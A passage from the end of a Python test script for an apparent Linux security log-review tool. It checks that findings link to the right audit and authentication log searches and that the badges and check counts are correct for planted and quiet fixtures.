          acts["A11"] == [("Open SELinux & Audit", "security", "sec_selinux", "A11"), ("Open the audit log", "log_collection", "log_viewer", "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=EXECVE")] and acts["A12"][1][3] == "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=KERN_MODULE" and acts["A13"][1][3] == "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=TIME_"
          and acts["A14"][1][3] == "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=key%3D" and acts["A15"][1][3] == "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=DAEMON_" and acts["L6"] == [("Open Logins & Accounts", "security", "sec_logins", "L6"), ("Open the secure log", "log_collection", "log_viewer", "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=useradd%2Cgroupadd%2Cusermod"), ("Open the audit log", "log_collection", "log_viewer", "sources=audit%2Faudit.log%2A%2Celse%3Adefault&q=ADD_USER%2CDEL_USER%2CUSER_MGMT%2CADD_GROUP%2CDEL_GROUP%2CGRP_MGMT")]
          and acts["L11"] == [("Open Logins & Accounts", "security", "sec_logins", "L11"), ("Open the secure log", "log_collection", "log_viewer", "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=Failed%20password")] and acts["L12"][1][3] == "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=Invalid%20user"
          and acts["L13"][1:] == [("Open SSH & Authentication", "security", "sec_ssh", "S11"), ("Open the secure log", "log_collection", "log_viewer", "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=pam_faillock")]
          and acts["L14"][1:] == [("Open Web Access Logs", "security", "sec_web", ""), ("Open the secure log", "log_collection", "log_viewer", "sources=secure%2A%2Cauth.log%2A%2Celse%3Adefault&q=authentication%20failure"), ("Open the mail log", "log_collection", "log_viewer", "sources=maillog%2A%2Cmail.log%2A%2Celse%3Adefault&q=auth%20failed%2Cauthentication%20failed")], acts)
    gp = security.parse(planted)
    areas = {x["sub_tab"]: x for x in gp["areas"]}
    check("14. the group page: SELinux & Audit is BAD now (A11 is High) with 15 checks, Logins & Accounts has 14; no new card",
          areas["sec_selinux"]["badge"] == "bad" and areas["sec_selinux"]["counts"]["total"] == 15 and areas["sec_logins"]["counts"]["total"] == 14 and len(gp["areas"]) == 8 and any(f["title"].startswith("SELinux & Audit: A11 ") for f in gp["findings"]), areas["sec_selinux"])
    gq = security.parse(quiet)
    areas = {x["sub_tab"]: x for x in gq["areas"]}
    check("14. quiet: both cards are GOOD", areas["sec_selinux"]["badge"] == "good" and areas["sec_logins"]["badge"] == "good" and areas["sec_selinux"]["counts"]["pass"] == 15 and areas["sec_logins"]["counts"]["pass"] == 14, (areas["sec_selinux"], areas["sec_logins"]))
finally:
    shutil.rmtree(WORK, ignore_errors=True)

failed_checks = [label for label, ok in results if not ok]
print(f"\n{len(results) - len(failed_checks)}/{len(results)} checks passed")
sys.exit(1 if failed_checks else 0)
